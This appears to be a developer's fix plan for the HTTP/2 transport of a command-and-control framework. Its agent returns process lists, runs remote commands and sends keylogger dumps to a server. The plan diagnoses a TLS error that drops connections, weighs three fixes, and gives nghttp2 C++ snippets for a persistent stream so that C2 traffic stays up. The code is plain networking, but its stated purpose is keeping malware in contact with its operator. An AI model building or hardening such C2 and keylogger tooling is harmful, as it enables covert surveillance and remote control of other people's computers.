# HTTP/2 SSL Error Fix Plan

## Problem Statement

After 1-2 successful HTTP/2 exchanges, the server's `trySslRead` returns
`SSL_ERROR_SSL` (fatal TLS protocol error). The connection drops, the agent
reconnects, and the cycle repeats — preventing persistent C2 communication
over HTTP/2.

### Observed Sequence

```
Client                      Server
  │                           │
  │── stream 1: POST ───────►│  (magic byte 0x00 greeting)
  │◄── stream 1: HTTP 200 ──│  (64-byte greeting, END_STREAM)
  │                           │
  │── stream 3: POST ───────►│  (SYS_RES_INFO)
  │◄── stream 3: HTTP 200 ──│  (PROC_LIST_REQ, END_STREAM)
  │                           │
  │── stream 5: POST ───────►│  (PROC_LIST_RES)
  │◄── ??? ─────────────────│  SSL_ERROR_SSL here
```

After receiving stream 5 DATA, the server tries to read more data and gets
`SSL_ERROR_SSL` with no specific OpenSSL error reason string.

---

## Root Cause Analysis

### Hypothesis 1: Heartbeat PING on Closed Streams

The server sends PING to every HTTP/2 client every 5 seconds via
`sendToHttp2Client`, which calls `sendResponse` using `last_stream_id`.
After the exchange on stream 5, `last_stream_id` is 5. When the heartbeat
fires, it tries `nghttp2_submit_response` on stream 5 — but stream 5 is
already closed (server sent END_STREAM in its response).

**Evidence:** The server's `SEND` frame log shows `type=1 stream=5` (HEADERS)
being sent even after the client has disconnected. `nghttp2_submit_response`
on a closed stream returns an error, and the ignored return value may leave
the nghttp2 session in an inconsistent state.

**Counter-evidence:** The error occurs even before the first heartbeat
(within the first 5 seconds), and the `sendResponse` check for
`nghttp2_submit_response` returning non-zero should prevent cascade.

### Hypothesis 2: RST_STREAM from Client

After the server's response on stream 3 or 5, the client's nghttp2 session
sends RST_STREAM with `PROTOCOL_ERROR`, causing the server's SSL layer to
see a TLS alert and produce `SSL_ERROR_SSL`.

**Evidence:** Earlier logs (before `nghttp2_submit_response` fix) showed
`onFrameRecv type=3 stream=3` (RST_STREAM) before the SSL error.

**Counter-evidence:** After switching to `nghttp2_submit_response`, RST_STREAM
frames are no longer observed — the SSL error occurs directly.

### Hypothesis 3: nghttp2 Session State Corruption

The server's `nghttp2_session_send` is called from multiple places:
- `trySslRead` (after `nghttp2_session_mem_recv`)
- `sendResponse` (inside `onHttp2Data` callback)
- `trySslAccept` (during initial handshake)

These nested calls might corrupt the nghttp2 session's internal state,
causing subsequent frame submissions to fail in ways that trigger SSL
errors.

**Evidence:** The `sendResponse` function calls `nghttp2_session_send`
which processes ALL pending outgoing frames, while we're already inside a
`trySslRead` that also calls `nghttp2_session_send`. This double-send
might create conflicting frame sequences.

---

## Proposed Solutions

### Solution A: Persistent Stream (Recommended)

**Concept:** Keep a single HTTP/2 stream open for the entire C2 session
instead of opening a new stream per message.

**Implementation:**

1. **Client side (`Http2Client`):**
   - On first `send()` (greeting), open stream 1 via `nghttp2_submit_request`
     with a data provider that NEVER signals `NGHTTP2_DATA_FLAG_EOF`.
     Instead, keep the data provider registered and feed data on demand.
   - On subsequent `send()` calls, submit additional DATA frames on the
     same stream via `nghttp2_submit_data` without END_STREAM.
   - The `onDataProviderRead` callback must support multiple invocations:
     instead of clearing the vector and signaling EOF, it should support
     a queue-based approach where data is dequeued as nghttp2 requests it.

2. **Server side (`Http2Server`):**
   - After receiving the initial POST, respond on stream 1 WITHOUT
     `NGHTTP2_DATA_FLAG_EOF` — keep the stream open.
   - For subsequent data (commands, PING), submit DATA frames on stream 1
     via `nghttp2_submit_data` (not `nghttp2_submit_response`, which
     implicitly creates a new HEADERS + DATA sequence).
   - Track `active_stream_id` per client instead of `last_stream_id`.

3. **Key changes:**
   - `nghttp2_submit_response` → `nghttp2_submit_headers` (for initial
     response) + `nghttp2_submit_data` (for ongoing data)
   - `onDataChunkRecv` must be verified to work for DATA frames on the
     persistent stream (the earlier issue was caused by the duplicate
     preface bug, which is now fixed)

**Risks:**
- nghttp2 may not support sending DATA frames without an intervening
  HEADERS frame on the same stream (depends on implementation)
- Flow control: the initial window size may be exhausted quickly
- The `onDataProviderRead` queue approach adds complexity

### Solution B: Agent-Side Polling

**Concept:** The agent periodically opens a new stream (even when idle)
so the server can piggyback responses.

**Implementation:**

1. **Agent side:**
   - Add a background timer (e.g., every 2 seconds) that sends an empty
     POST to the server when no other communication is pending.
   - The server's response on this polling POST can carry pending commands
     (PING, CMD_REQ, KEYLOG_DUMP, etc.).
   - This is similar to the keylogger dump mechanism but for all
     server-to-agent communication.

2. **Server side:**
   - Buffer outgoing commands in a per-client queue.
   - When a POST arrives on a new stream, check the queue and send all
     pending commands in the response before closing the stream.
   - Remove the heartbeat PING for HTTP/2 clients (replaced by polling).

3. **Key files to modify:**
   - `client/src/Agent.cpp` — add polling timer thread
   - `client/src/Http2Client.cpp` — support empty POSTs
   - `server/src/network/server.cpp` — queue commands per HTTP/2 client

**Risks:**
- Adds latency (up to 2 seconds) for server-to-agent commands
- Increases bandwidth (polling overhead)
- Requires a new thread or timer in the agent

### Solution C: Stream Lifecycle Tracking

**Concept:** The server tracks which streams are active and only sends
responses on open streams. When all streams are closed, the server waits
for new client-initiated streams.

**Implementation:**

1. Add an `nghttp2_stream` check in `sendResponse`:
   ```cpp
   nghttp2_stream* stream = nghttp2_session_find_stream(
       client.session, stream_id);
   if (!stream || nghttp2_stream_is_closed(stream)) {
       return -1;  // stream not available
   }
   ```

2. Buffer server-to-agent commands (PING, CMD_REQ, KEYLOG_DUMP) in a
   per-client queue when no active stream is available.

3. When the client opens a new stream (HEADERS received in
   `onBeginHeaders`), drain the command queue into the response.

4. Replace the heartbeat PING with a check that only sends PING when
   an active stream exists.

**Risks:**
- `nghttp2_session_find_stream` may not be available in all nghttp2
  versions (it's a public API function)
- Command latency while waiting for client to open a stream
- Queue management adds complexity

---

## Recommended Approach: Solution A (Persistent Stream)

### Rationale

1. **Minimal latency** — commands flow immediately without polling delay
2. **Low overhead** — no extra frames for stream creation
3. **Matches the TCP model** — single persistent byte stream
4. **All prerequisites are now fixed** — the earlier `onDataChunkRecv`
   failure was caused by the duplicate preface + wrong header bugs, both
   of which are resolved

### Implementation Steps

#### Step 1: Client-side data queue

Replace `m_post_data` (single-shot vector) with a `std::deque<std::vector<uint8_t>>`
data queue. The `onDataProviderRead` callback dequeues data chunks instead
of reading from a single vector:

```cpp
ssize_t Http2Client::onDataProviderRead(..., uint32_t* data_flags, ...) {
    auto* queue = static_cast<std::deque<std::vector<uint8_t>>*>(source->ptr);
    if (!queue || queue->empty()) {
        *data_flags = NGHTTP2_DATA_FLAG_NO_END_STREAM;
        return 0;  // never EOF — stream stays open
    }
    auto& chunk = queue->front();
    size_t to_copy = std::min(len, chunk.size());
    std::memcpy(buf, chunk.data(), to_copy);
    chunk.erase(chunk.begin(), chunk.begin() + to_copy);
    if (chunk.empty()) queue->pop_front();
    return to_copy;
}
```

#### Step 2: Initial stream creation

On the first `send()` call, open stream 1 with the data provider registered.
Do NOT send `nghttp2_submit_data` with EOF:

```cpp
if (!m_stream_open) {
    m_stream_id = nghttp2_submit_request(m_session, nullptr,
        REQUEST_HEADERS, NUM_REQUEST_HEADERS, &persistent_provider, nullptr);
    m_stream_open = true;
}
```

#### Step 3: Subsequent sends

Push data to the queue and call `nghttp2_session_send` to flush:

```cpp
m_data_queue.push_back(std::vector<uint8_t>(data, data + len));
int rv = nghttp2_session_send(m_session);
```

#### Step 4: Server-side persistent response

In `onHttp2Data`, after the greeting, respond on the same stream WITHOUT
closing it:

```cpp
// Send response on same stream, no END_STREAM
nghttp2_submit_headers(client.session, NGHTTP2_FLAG_END_HEADERS,
    stream_id, nullptr, response_headers, 1, nullptr);
nghttp2_submit_data(client.session, NGHTTP2_FLAG_NONE,
    stream_id, &provider);  // provider uses NGHTTP2_DATA_FLAG_NO_END_STREAM
```

#### Step 5: Server-side keep-alive

The heartbeat PING uses `nghttp2_submit_data` on the active stream ID
(not `last_stream_id`). Store `active_stream_id` per client:

```cpp
struct HttpClient {
    int32_t active_stream_id;  // set on first POST
    // ...
};
```

#### Step 6: Remove `sendToHttp2Client`'s response-on-`last_stream_id`

Replace with direct `nghttp2_submit_data` on `active_stream_id`:

```cpp
int Server::sendToHttp2Client(int http2_id, uint16_t opcode,
                               const std::string& payload) {
    auto* ctx = findHttp2Client(http2_id);
    if (!ctx || ctx->active_stream_id <= 0) return -1;
    // ... encrypt packet, submit DATA on active_stream_id
}
```

### Testing Plan

1. **Unit test:** Verify `onDataProviderRead` dequeues correctly
2. **Integration test:** Single exchange over HTTP/2, verify stream stays open
3. **Heartbeat test:** Verify PING/PONG over persistent stream
4. **Keylogger test:** Verify keylog data piggybacked on PONG over persistent stream
5. **Stress test:** 100+ exchanges on the same persistent stream

### Fallback

If the persistent stream approach fails (e.g., nghttp2 doesn't support
DATA-only frames on an already-established stream), fall back to
**Solution B (Polling)** which is simpler and uses the existing
request-response infrastructure.
